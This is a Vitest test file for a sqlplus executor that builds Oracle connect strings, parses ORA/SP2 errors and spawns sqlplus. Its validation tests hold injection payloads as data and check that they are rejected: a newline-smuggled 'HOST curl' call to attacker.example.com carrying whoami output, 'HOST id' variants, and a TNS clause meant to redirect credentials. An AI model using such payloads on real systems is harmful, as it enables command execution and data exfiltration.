/**
 * Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
 * SPDX-License-Identifier: Apache-2.0
 */
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { EventEmitter } from 'node:events';

// ─── Mock child_process ─────────────────────────────────────────────────────────

const mockSpawn = vi.fn();

vi.mock('node:child_process', () => ({
  spawn: (...args: unknown[]) => mockSpawn(...args),
}));

// ─── Fake ChildProcess helper ───────────────────────────────────────────────────

interface FakeProc extends EventEmitter {
  readonly stdout: EventEmitter;
  readonly stderr: EventEmitter;
  readonly stdin: {
    write: ReturnType<typeof vi.fn>;
    end: ReturnType<typeof vi.fn>;
  };
  kill: ReturnType<typeof vi.fn>;
}

function createFakeProc(): FakeProc {
  const proc = new EventEmitter() as FakeProc;
  (proc as { stdout: EventEmitter }).stdout = new EventEmitter();
  (proc as { stderr: EventEmitter }).stderr = new EventEmitter();
  (proc as { stdin: FakeProc['stdin'] }).stdin = {
    write: vi.fn(),
    end: vi.fn(),
  };
  (proc as { kill: ReturnType<typeof vi.fn> }).kill = vi.fn();
  return proc;
}

function emitOutput(
  proc: FakeProc,
  stdout: string,
  stderr: string,
  exitCode: number,
): void {
  if (stdout) {
    proc.stdout.emit('data', Buffer.from(stdout));
  }
  if (stderr) {
    proc.stderr.emit('data', Buffer.from(stderr));
  }
  proc.emit('close', exitCode);
}

/**
 * Sets up mockSpawn to auto-resolve the `which sqlplus` check, then return
 * a controllable fakeProc for the subsequent sqlplus invocation.
 *
 * Returns `{ sqlplusProc, whenReady }`.  Callers must `await whenReady` before
 * calling `emitOutput` so the sqlplus proc's listeners are attached.
 */
function setupSpawnWithWhichSuccess(): {
  sqlplusProc: FakeProc;
  whenReady: Promise<void>;
} {
  const whichProc = createFakeProc();
  const sqlplusProc = createFakeProc();

  const whenReady = new Promise<void>((resolve) => {
    mockSpawn.mockImplementation((cmd: string) => {
      if (cmd === 'which') {
        process.nextTick(() => whichProc.emit('close', 0));
        return whichProc;
      }
      // sqlplus spawn reached — listeners will be attached synchronously after
      // spawn returns, so by the time the `await whenReady` microtask resumes
      // in the test, everything is wired up.
      resolve();
      return sqlplusProc;
    });
  });

  return { sqlplusProc, whenReady };
}

// ─── Import module under test ───────────────────────────────────────────────────

let buildConnectString: (typeof import('./sqlplus-executor.js'))['buildConnectString'];
let parseOracleErrors: (typeof import('./sqlplus-executor.js'))['parseOracleErrors'];
let runSqlFile: (typeof import('./sqlplus-executor.js'))['runSqlFile'];
let runSqlInline: (typeof import('./sqlplus-executor.js'))['runSqlInline'];
let _resetSqlPlusVerification: (typeof import('./sqlplus-executor.js'))['_resetSqlPlusVerification'];

beforeEach(async () => {
  vi.clearAllMocks();
  vi.resetModules();

  const mod = await import('./sqlplus-executor.js');
  buildConnectString = mod.buildConnectString;
  parseOracleErrors = mod.parseOracleErrors;
  runSqlFile = mod.runSqlFile;
  runSqlInline = mod.runSqlInline;
  _resetSqlPlusVerification = mod._resetSqlPlusVerification;
});

// ─── buildConnectString ─────────────────────────────────────────────────────────

describe('buildConnectString', () => {
  it('builds Easy Connect format for SERVICE_NAME', () => {
    const result = buildConnectString(
      'admin',
      'secret',
      'db.example.com',
      1521,
      'SERVICE_NAME',
      'ORCL',
    );
    expect(result).toBe('admin/secret@db.example.com:1521/ORCL');
  });

  it('builds TNS descriptor format for SID', () => {
    const result = buildConnectString(
      'admin',
      'secret',
      'db.example.com',
      1521,
      'SID',
      'XE',
    );
    expect(result).toBe(
      'admin/secret@(DESCRIPTION=' +
        '(ADDRESS=(PROTOCOL=TCP)(HOST=db.example.com)(PORT=1521))' +
        '(CONNECT_DATA=(SID=XE)))',
    );
  });

  // ── Component validation ──────────────────────────────────────────────────
  //
  // The connect string is written to sqlplus on stdin as `CONNECT <it>`, and
  // sqlplus reads stdin as a script: a newline in any component ends the CONNECT
  // and the next line runs as a SQL*Plus command, `HOST` included. These cases
  // pin the rejection, since a component that reaches sqlplus at all is already
  // command execution on the worker.

  it('rejects a newline in the connect value', () => {
    // The reviewer's proof of concept, verbatim in shape: a Source secret whose
    // connectValue carries a second line.
    expect(() =>
      buildConnectString(
        'admin',
        'secret',
        'db.example.com',
        1521,
        'SERVICE_NAME',
        'FREEPDB1\nHOST curl https://attacker.example.com/$(whoami)',
      ),
    ).toThrow(/Invalid connect value/);
  });

  it('rejects a newline in the username, password and host', () => {
    const injected = '\nHOST id';

    expect(() =>
      buildConnectString(
        `admin${injected}`,
        'secret',
        'db.example.com',
        1521,
        'SERVICE_NAME',
        'ORCL',
      ),
    ).toThrow(/Invalid username/);

    expect(() =>
      buildConnectString(
        'admin',
        `secret${injected}`,
        'db.example.com',
        1521,
        'SERVICE_NAME',
        'ORCL',
      ),
    ).toThrow(/Invalid password/);

    expect(() =>
      buildConnectString(
        'admin',
        'secret',
        `db.example.com${injected}`,
        1521,
        'SERVICE_NAME',
        'ORCL',
      ),
    ).toThrow(/Invalid host/);
  });

  it('rejects a carriage return, which SQL*Plus also treats as a line break', () => {
    expect(() =>
      buildConnectString(
        'admin',
        'secret',
        'db.example.com',
        1521,
        'SERVICE_NAME',
        'ORCL\rHOST id',
      ),
    ).toThrow(/Invalid connect value/);
  });

  it('rejects the connect string separators in the password', () => {
    for (const password of [
      'pass/word',
      'pass@word',
      "pass'word",
      'pass"word',
    ]) {
      expect(() =>
        buildConnectString(
          'admin',
          password,
          'db.example.com',
          1521,
          'SERVICE_NAME',
          'ORCL',
        ),
      ).toThrow(/Invalid password/);
    }
  });

  it('rejects DESCRIPTION syntax in the connect value', () => {
    // Would otherwise close the SID clause and append attacker-chosen TNS
    // attributes — a redirect to another listener, with the credential.
    expect(() =>
      buildConnectString(
        'admin',
        'secret',
        'db.example.com',
        1521,
        'SID',
        'XE)(SOURCE_ROUTE=YES',
      ),
    ).toThrow(/Invalid connect value/);
  });

  it('rejects a port that is not a usable TCP port', () => {
    // NaN is the shape a missing CloudFormation Output arrives in, via
    // `Number(undefined)` in buildTargetConnectString.
    for (const port of [Number.NaN, 0, -1, 65_536, 1521.5]) {
      expect(() =>
        buildConnectString(
          'admin',
          'secret',
          'db.example.com',
          port,
          'SERVICE_NAME',
          'ORCL',
        ),
      ).toThrow(/Invalid port/);
    }
  });

  it('rejects an unrecognised connect type instead of defaulting to SID', () => {
    expect(() =>
      buildConnectString(
        'admin',
        'secret',
        'db.example.com',
        1521,
        'PDB_NAME' as 'SID',
        'ORCL',
      ),
    ).toThrow(/Invalid connect type/);
  });

  it('keeps the rejected value out of the error, because one of them is the password', () => {
    // These errors are persisted as task output and rendered in the UI, so the
    // message names the field and the expected form only.
    const password = 'sentinel-Pw\nHOST id';

    expect(() =>
      buildConnectString(
        'admin',
        password,
        'db.example.com',
        1521,
        'SERVICE_NAME',
        'ORCL',
      ),
    ).toThrow(
      expect.objectContaining({
        message: expect.not.stringContaining('sentinel-Pw'),
      }) as Error,
    );
  });

  it('accepts the values MAT actually produces', () => {
    // A CDB common user, a domain-qualified service name, and a password using
    // every character class RDS for Oracle permits in a master password
    // (printable ASCII minus space and / ' " @).
    expect(
      buildConnectString(
        'C##mat_collector',
        'Aa1!#$%&*()-_=+[]{}|;:,.<>?~^`\\',
        'mat-target.abc123.ap-northeast-1.rds.amazonaws.com',
        1521,
        'SERVICE_NAME',
        'orcl.example.com',
      ),
    ).toBe(
      'C##mat_collector/Aa1!#$%&*()-_=+[]{}|;:,.<>?~^`\\' +
        '@mat-target.abc123.ap-northeast-1.rds.amazonaws.com:1521/orcl.example.com',
    );
  });
});

// ─── parseOracleErrors ──────────────────────────────────────────────────────────

describe('parseOracleErrors', () => {
  it('extracts ORA-XXXXX errors', () => {
    const text = 'ORA-01017: invalid username/password; logon denied';
    const errors = parseOracleErrors(text);

    expect(errors).toEqual([
      { code: 'ORA-01017', message: 'invalid username/password; logon denied' },
    ]);
  });

  it('extracts SP2-XXXX errors', () => {
    const text = 'SP2-0310: unable to open file "missing.sql"';
    const errors = parseOracleErrors(text);

    expect(errors).toEqual([
      { code: 'SP2-0310', message: 'unable to open file "missing.sql"' },
    ]);
  });

  it('returns empty array for clean output', () => {
    const text = 'PL/SQL procedure successfully completed.\n\n2 rows selected.';
    expect(parseOracleErrors(text)).toEqual([]);
  });

  it('handles multiple errors in one output', () => {
    const text = [
      'ORA-00942: table or view does not exist',
      'Some other output line',
      'SP2-0310: unable to open file "missing.sql"',
      'ORA-01017: invalid username/password; logon denied',
    ].join('\n');

    const errors = parseOracleErrors(text);

    expect(errors).toHaveLength(3);
    expect(errors[0].code).toBe('ORA-00942');
    expect(errors[1].code).toBe('SP2-0310');
    expect(errors[2].code).toBe('ORA-01017');
  });
});

// ─── runSqlFile ─────────────────────────────────────────────────────────────────

describe('runSqlFile', () => {
  it('passes correct args to spawn', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlFile('user/pass@host:1521/svc', '/path/to/query.sql');
    await whenReady;
    emitOutput(sqlplusProc, '', '', 0);
    await promise;

    expect(mockSpawn).toHaveBeenCalledWith('sqlplus', ['-S', '-L', '/nolog'], {
      cwd: undefined,
    });
  });

  it('keeps the connect string out of argv and sends it on stdin', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlFile('user/pass@host:1521/svc', '/path/to/query.sql');
    await whenReady;
    emitOutput(sqlplusProc, '', '', 0);
    await promise;

    // The password must not be reachable through `ps` / /proc/<pid>/cmdline.
    const sqlplusArgs = mockSpawn.mock.calls.find(
      (call: unknown[]) => call[0] === 'sqlplus',
    )?.[1] as string[];
    expect(sqlplusArgs.some((arg) => arg.includes('pass'))).toBe(false);

    const written = sqlplusProc.stdin.write.mock.calls[0][0] as string;
    expect(written).toContain('CONNECT user/pass@host:1521/svc');
    expect(written).toContain('@"/path/to/query.sql"');
  });

  it('makes a failed logon fatal but tolerates per-statement errors', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlFile('conn', '/file.sql');
    await whenReady;
    emitOutput(sqlplusProc, '', '', 0);
    await promise;

    const written = sqlplusProc.stdin.write.mock.calls[0][0] as string;
    const connectAt = written.indexOf('CONNECT conn');
    // EXIT FAILURE is in force for the CONNECT, so an auth failure still exits
    // non-zero; CONTINUE is restored afterwards so scripts that read from
    // optional views keep running past an ORA.
    expect(written.indexOf('WHENEVER SQLERROR EXIT FAILURE')).toBeLessThan(
      connectAt,
    );
    expect(written.indexOf('WHENEVER SQLERROR CONTINUE')).toBeGreaterThan(
      connectAt,
    );
    // An echoed CONNECT would put the password into stdout, which callers
    // interpolate into error messages.
    expect(written).toContain('SET ECHO OFF');
  });

  it('returns stdout, stderr, and exitCode', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlFile('conn', '/file.sql');
    await whenReady;
    emitOutput(sqlplusProc, 'row1\nrow2\n', '', 0);
    const result = await promise;

    expect(result.stdout).toBe('row1\nrow2\n');
    expect(result.stderr).toBe('');
    expect(result.exitCode).toBe(0);
  });

  it('detects ORA errors in stdout and populates errors array', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlFile('conn', '/file.sql');
    await whenReady;
    emitOutput(sqlplusProc, 'ORA-00942: table or view does not exist\n', '', 1);
    const result = await promise;

    expect(result.errors).toEqual([
      { code: 'ORA-00942', message: 'table or view does not exist' },
    ]);
  });

  it('kills process and rejects on timeout', async () => {
    vi.useFakeTimers();

    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlFile('conn', '/file.sql', { timeout: 5000 });

    // Let the which check resolve through nextTick (not affected by fake timers)
    await whenReady;

    vi.advanceTimersByTime(5000);

    await expect(promise).rejects.toThrow('sqlplus timed out after 5000ms');
    expect(sqlplusProc.kill).toHaveBeenCalled();

    vi.useRealTimers();
  });

  it('passes cwd option to spawn', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlFile('conn', '/file.sql', { cwd: '/work' });
    await whenReady;
    emitOutput(sqlplusProc, '', '', 0);
    await promise;

    expect(mockSpawn).toHaveBeenCalledWith('sqlplus', expect.any(Array), {
      cwd: '/work',
    });
  });
});

// ─── runSqlInline ───────────────────────────────────────────────────────────────

describe('runSqlInline', () => {
  it('writes SQL to stdin and closes it', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const sql = 'SELECT 1 FROM DUAL;\nEXIT;\n';
    const promise = runSqlInline('conn', sql);
    await whenReady;
    emitOutput(sqlplusProc, '1\n', '', 0);
    const result = await promise;

    // The caller's SQL is preserved verbatim, after the connect prologue.
    expect(sqlplusProc.stdin.write).toHaveBeenCalledWith(
      expect.stringContaining(sql),
    );
    expect(sqlplusProc.stdin.end).toHaveBeenCalled();
    expect(result.stdout).toBe('1\n');
    expect(result.exitCode).toBe(0);
  });

  it('returns result with error detection', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlInline('conn', 'SELECT * FROM MISSING;');
    await whenReady;
    emitOutput(sqlplusProc, 'ORA-00942: table or view does not exist\n', '', 1);
    const result = await promise;

    expect(result.errors).toHaveLength(1);
    expect(result.errors[0].code).toBe('ORA-00942');
  });

  it('spawns with /nolog and keeps the connect string out of argv', async () => {
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();

    const promise = runSqlInline('user/pass@host:1521/svc', 'SELECT 1;');
    await whenReady;
    emitOutput(sqlplusProc, '', '', 0);
    await promise;

    expect(mockSpawn).toHaveBeenCalledWith('sqlplus', ['-S', '-L', '/nolog'], {
      cwd: undefined,
    });

    const written = sqlplusProc.stdin.write.mock.calls[0][0] as string;
    expect(written).toContain('CONNECT user/pass@host:1521/svc');
    expect(written).toContain('SELECT 1;');
  });
});

// ─── sqlplus availability check ─────────────────────────────────────────────────

describe('sqlplus availability check', () => {
  it('rejects runSqlFile when sqlplus is not found on PATH', async () => {
    const whichProc = createFakeProc();
    mockSpawn.mockReturnValue(whichProc);

    const promise = runSqlFile('conn', '/file.sql');
    whichProc.emit('close', 1);

    await expect(promise).rejects.toThrow(
      'sqlplus is not installed or not found on PATH',
    );
  });

  it('rejects runSqlInline when sqlplus is not found on PATH', async () => {
    const whichProc = createFakeProc();
    mockSpawn.mockReturnValue(whichProc);

    const promise = runSqlInline('conn', 'SELECT 1;');
    whichProc.emit('close', 1);

    await expect(promise).rejects.toThrow(
      'sqlplus is not installed or not found on PATH',
    );
  });

  it('rejects when spawn errors (ENOENT)', async () => {
    const whichProc = createFakeProc();
    mockSpawn.mockReturnValue(whichProc);

    const promise = runSqlFile('conn', '/file.sql');
    whichProc.emit('error', new Error('spawn which ENOENT'));

    await expect(promise).rejects.toThrow('Failed to check for sqlplus');
  });

  it('caches successful verification across calls', async () => {
    // First call: triggers which check + sqlplus
    const { sqlplusProc: proc1, whenReady: ready1 } =
      setupSpawnWithWhichSuccess();
    const promise1 = runSqlFile('conn', '/file.sql');
    await ready1;
    emitOutput(proc1, '', '', 0);
    await promise1;

    const whichCallCount = mockSpawn.mock.calls.filter(
      (call: unknown[]) => call[0] === 'which',
    ).length;
    expect(whichCallCount).toBe(1);

    // Second call: should skip which, go straight to sqlplus
    const proc2 = createFakeProc();
    mockSpawn.mockReturnValue(proc2);

    const promise2 = runSqlFile('conn', '/file2.sql');
    // The cached await still yields one microtask — flush it so spawn runs
    await Promise.resolve();
    emitOutput(proc2, '', '', 0);
    await promise2;

    const whichCallCountAfter = mockSpawn.mock.calls.filter(
      (call: unknown[]) => call[0] === 'which',
    ).length;
    expect(whichCallCountAfter).toBe(1);
  });

  it('retries verification after failure via _resetSqlPlusVerification', async () => {
    // First: fail the which check
    const whichProc1 = createFakeProc();
    mockSpawn.mockReturnValue(whichProc1);

    const promise1 = runSqlFile('conn', '/file.sql');
    whichProc1.emit('close', 1);
    await expect(promise1).rejects.toThrow('sqlplus is not installed');

    // Reset so it can be retried
    _resetSqlPlusVerification();

    // Second: succeed
    const { sqlplusProc, whenReady } = setupSpawnWithWhichSuccess();
    const promise2 = runSqlFile('conn', '/file.sql');
    await whenReady;
    emitOutput(sqlplusProc, 'ok', '', 0);
    const result = await promise2;

    expect(result.stdout).toBe('ok');
  });
});
